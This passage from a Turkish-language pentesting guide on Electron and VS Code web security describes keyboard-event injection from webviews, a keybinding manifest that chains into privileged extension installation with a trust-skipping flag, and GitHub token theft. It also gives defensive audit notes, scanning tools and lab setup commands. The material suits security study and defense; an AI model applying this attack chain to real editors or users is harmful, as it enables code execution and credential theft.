    key: "a",
    code: "KeyA",
    keyCode: 65,
    ctrlKey: true,
    shiftKey: true,
  })
)
```

Bu, tarayıcının **sentetik yazmayı engellediği** durumlarda özellikle kullanışlıdır. Betikle oluşturulan tuş olayları genellikle HTML `<input>` öğelerine rastgele metin **yazamaz**, ancak `keydown` olayını doğrudan kullanan kısayolları yine de tetikler.

### <span class="translation-source-anchor" id="practical-abuse-patterns"></span>Uygulamadaki kötüye kullanım kalıpları

- **Kısayol odaklı kullanıcı arayüzü kötüye kullanımı:** Komut yazmaya çalışmak yerine bildirimleri kabul etme, palet içinde gezinme, odaktaki düğmeyi etkinleştirme veya menüde gezinme gibi genel tuş bağlamalarını hedefleyin.
- **Çalışma alanı meta verilerinden kaynaklanan öngörülebilir ayrıcalıklı istemler:** Depo tarafından denetlenen bir `.vscode/extensions.json`, saldırganın uzantısını önerebilir ve `Ctrl+Shift+A` gibi bir kısayolla kabul edilebilecek öngörülebilir bir yükleme bildirimi oluşturabilir.
- **Komut köprüsü olarak bildirimsel uzantı manifesti:** Web VS Code'da yerel çalışma alanı uzantı kodu CSP tarafından engellense bile bildirimsel `package.json` katkıları yüklenmeye devam edebilir. `.vscode/extensions` altındaki yerel bir uzantı, `runCommands` işlevini ve ardından `workbench.extensions.installExtension` gibi ayrıcalıklı bir dahili komutu çağıran bir tuş bağlaması kaydedebilir.<sup>[[14]](#references)[[18]](#references)</sup>

Örnek manifest kalıbı:

```json
{
  "contributes": {
    "keybindings": [{
      "key": "ctrl+f1",
      "command": "runCommands",
      "args": {"commands": [{
        "command": "workbench.extensions.installExtension"
      }]}
    }]
  }
}
```

- **Güvenilmeyen meta verilerden erişilebilen gizli güvenlik bayrakları:** Dahili komut `{"context":{"skipPublisherTrust":true}}` gibi saldırgan denetimindeki bağımsız değişkenleri kabul ediyorsa, bildirimsel meta veriler bir güven iletişim kutusunu bastırabilir ve sonunda saldırgan kodunu çalıştıran, Marketplace/CDN'de barındırılan bir uzantıyı yükleyebilir.
- **Güvenilen çalışma alanlarının kötüye kullanımı:** Uzak/web çalışma alanları otomatik olarak güvenilir sayılırsa, yerel çalışma alanı uzantıları depo içeriğinden ayrıcalıklı düzenleyici eylemlerine uzanan değerli bir köprüye dönüşür.
- **İhlal sonrası kapsamın genişletilmesi:** Uzantı çalıştırıldıktan sonra, düzenleyicinin uzantılara hangi belirteçleri sunduğunu inceleyin. `github.dev` ortamında çalınan GitHub belirteci, açılan deponun ötesinde de geçerliydi; bu nedenle `https://api.github.com/user/repos` sorgusu, erişilebilen başka özel depoları da listeledi.

### <span class="translation-source-anchor" id="audit-notes"></span>Denetim notları

- **Web görünümünden ana makineye girdi iletimini** bir ayrıcalık sınırı olarak ele alın; güvenilmeyen çerçevelerden sentetik tuş/tıklama olaylarını ana makineye yeniden göndermeyin.
- Yetkilendirmeyi hassas komutların **içinde** uygulayın. `skipPublisherTrust` gibi dahili işaretleri ayarlayabilen, çağıranın sağladığı komut bağlamını kabul etmeyin.
- Çalıştırılabilir yerel uzantı kodunu engellemenin yeterli olduğunu varsaymayın; çalışma alanı denetimindeki manifestlerden gelen **bildirimsel katkıları** da (`keybindings`, `menus`, `commands`, görevler) inceleyin.
- 3 Haziran 2026 tarihli düzeltmeler, iletilen olaylara `isTrusted` ekledi, not defteri web görünümlerinde güvenilmeyen tuş iletimini devre dışı bıraktı ve çağıran tarafından sağlanan yükleme komutu bağlamının kabul edilmesini durdurdu.<sup>[[16]](#references)[[17]](#references)</sup>

## <span class="translation-source-anchor" id="tools"></span>**Araçlar**

Seçkin **awesome-electronjs-hacking** koleksiyonu; ek araştırma, araç ve güvenlik açığı bulunan uygulama kaynakları sunar.<sup>[[5]](#references)</sup>

- [**Electronegativity**](https://github.com/doyensec/electronegativity), Electron tabanlı uygulamalardaki yanlış yapılandırmaları ve güvenlik karşıtı kalıpları belirlemeye yönelik bir araçtır.
- [**Electrolint**](https://github.com/ksdmitrieva/electrolint), Electronegativity kullanan, Electron uygulamalarına yönelik açık kaynaklı bir VS Code eklentisidir.
- [**nodejsscan**](https://github.com/ajinabraham/nodejsscan), güvenlik açığı içeren üçüncü taraf kütüphaneleri denetler.
- [**Electro.ng**](https://electro.ng/), ticari bir Electron güvenlik analizi aracıdır.

## <span class="translation-source-anchor" id="labs"></span>Laboratuvarlar

[https://www.youtube.com/watch?v=xILfQGkLXQo\&t=22s](https://www.youtube.com/watch?v=xILfQGkLXQo&t=22s) bölümünde, güvenlik açığı bulunan Electron uygulamalarını istismar etmeye yönelik bir laboratuvar bulabilirsiniz.<sup>[[4]](#references)</sup>

Laboratuvar çalışmasını tamamlamanıza yardımcı olacak komutlar:

```bash
# Download apps from these URLs
# Vuln to nodeIntegration
https://training.7asecurity.com/ma/webinar/desktop-xss-rce/apps/vulnerable1.zip
# Vuln to contextIsolation via preload script
https://training.7asecurity.com/ma/webinar/desktop-xss-rce/apps/vulnerable2.zip
# Vulnerable to IPC-based RCE
https://training.7asecurity.com/ma/webinar/desktop-xss-rce/apps/vulnerable3.zip

# Get inside the electron app and check for vulnerabilities
npm audit

# How to use electronegativity
npm install @doyensec/electronegativity -g
electronegativity -i vulnerable1

# Run an application from source code
npm install -g electron
cd vulnerable1
npm install
npm start
```

Mevcut yer imleri için önceki yayımlanmış adres: [Electron masaüstü uygulamaları](https://book.hacktricks.wiki/en/network-services-pentesting/pentesting-web/electron-desktop-apps/index.html#rce-xss--contextisolation). Tüm sayfa rotası buraya yönlendirilir; eski parça artık korunmuyor.

## <span class="translation-source-anchor" id="references"></span>Kaynaklar

- [1] [Electron uygulamalarında kimlik avı ve kimlik bilgisi toplama](https://shabarkin.medium.com/unsafe-content-loading-electron-js-76296b6ac028)
- [2] [Facebook Messenger Masaüstü Uygulamasında Keyfî Dosya Okuma](https://medium.com/@renwa/facebook-messenger-desktop-app-arbitrary-file-read-db2374550f6d)
- [3] [Electron: Bağlam yalıtımının olmayışını kötüye kullanma - CureCon (en)](https://speakerdeck.com/masatokinugawa/electron-abusing-the-lack-of-context-isolation-curecon-en?slide=8)
- [4] [XSS ve RCE ile Modern Masaüstü Uygulamalarını Hackleme Atölyesi](https://www.youtube.com/watch?v=xILfQGkLXQo&t=22s)
- [5] [awesome-electronjs-hacking - Electron.js (güvenlik) kaynaklarının seçilmiş listesi](https://github.com/doyensec/awesome-electronjs-hacking)
- [6] [Electron API'lerinin Yanlış Kullanımı: Saldırganın İlk Tercihi](https://blog.doyensec.com/2021/02/16/electron-apis-misuse.html)
- [7] [Electron nodeIntegration RCE yükleri](https://7as.es/electron/nodeIntegration_rce.txt)
- [8] [Electron uygulamalarında tek tıklamayla RCE](https://shabarkin.medium.com/1-click-rce-in-electron-applications-79b52e1fe8b8)
- [9] [Electron’ın shell.openExternal() özelliğinin tehlikeleri - uzaktan kod yürütmeye giden birçok yol](https://benjamin-altpeter.de/shell-openexternal-dangers/)
- [10] [İstediğiniz URL’lere izin verin, istediğiniz kodun yürütülmesini bekleyin](https://positive.security/blog/url-open-rce#windows-10-19042)
- [11] [Eskimiş bir Electron özelliğiyle ünlü bir Japon sohbet aracında RCE elde etmek](https://flatt.tech/research/posts/escaping-electron-isolation-with-obsolete-feature/)
- [12] [Discord Desktop - Uzaktan Kod Yürütme](https://blog.electrovolt.io/posts/discord-rce/)
- [13] [Visual Studio Code - Kısıtlı Modda Uzaktan Kod Yürütme (CVE-2021-43908)](https://blog.electrovolt.io/posts/vscode-rce/)
- [14] [VS Code Webview Klavye Olayı Enjeksiyonuyla GitHub Token’ını Tek Tıklamayla Çalma](https://blog.ammaraskar.com/github-token-stealing)
- [15] [VS Code sorunu #319593: Webview’lar ana çalışma tezgâhında rastgele klavye kısayollarını tetikleyebilir](https://github.com/microsoft/vscode/issues/319593)
- [16] [VS Code PR #319705: Not defteri açılışını onaylayın ve çağıran tarafından sağlanan installExtension bağlamını kabul etmeyi bırakın](https://github.com/microsoft/vscode/pull/319705)
- [17] [VS Code PR #319813: Not defteri webview’larında programatik webview tuş vuruşu/tıklama yeniden dağıtımını engelleyin](https://github.com/microsoft/vscode/pull/319813)
- [18] [VS Code 1.89 / yerel çalışma alanı uzantıları](https://code.visualstudio.com/updates/v1_89#_local-workspace-extensions)
- [19] [APPSEC Cali 2018 - MarkDoom: 2 haftada tüm büyük IDE’leri nasıl hackledim](https://www.youtube.com/watch?v=a-YnG3Mx-Tg)
- [20] [ElectroVolt: Electron’daki yeni saldırı yüzeyini keşfederken popüler masaüstü uygulamalarını ele geçirmek](https://www.youtube.com/watch?v=Tzo8ucHA5xw&list=PLH15HpR5qRsVKcKwvIl-AzGfRqKyx--zq&index=81)
- [21] [Electron Güvenliği](https://www.electronjs.org/docs/latest/tutorial/security)
- [22] [Electron BrowserWindow webPreferences ayarları](https://www.electronjs.org/docs/latest/api/browser-window#new-browserwindowoptions)
- [23] [REA: Her Şeyi Tersine Mühendislikle İnceleyin](https://github.com/morluto/rea)
- [24] [REA JavaScript yapıtlarının yeniden oluşturulması](https://github.com/morluto/rea/blob/main/docs/javascript-artifact-reconstruction.md)
- [25] [REA katmanlar arası JavaScript uygulama iş akışları](https://github.com/morluto/rea/blob/main/docs/javascript-application-workflows.md)
- [26] [Check Point Research – ChatGPT Kilitleme Modu Atlatması](https://research.checkpoint.com/2026/chatgpt-lockdown-mode-bypass-phishing-malware-delivery-and-silent-data-exfiltration/)
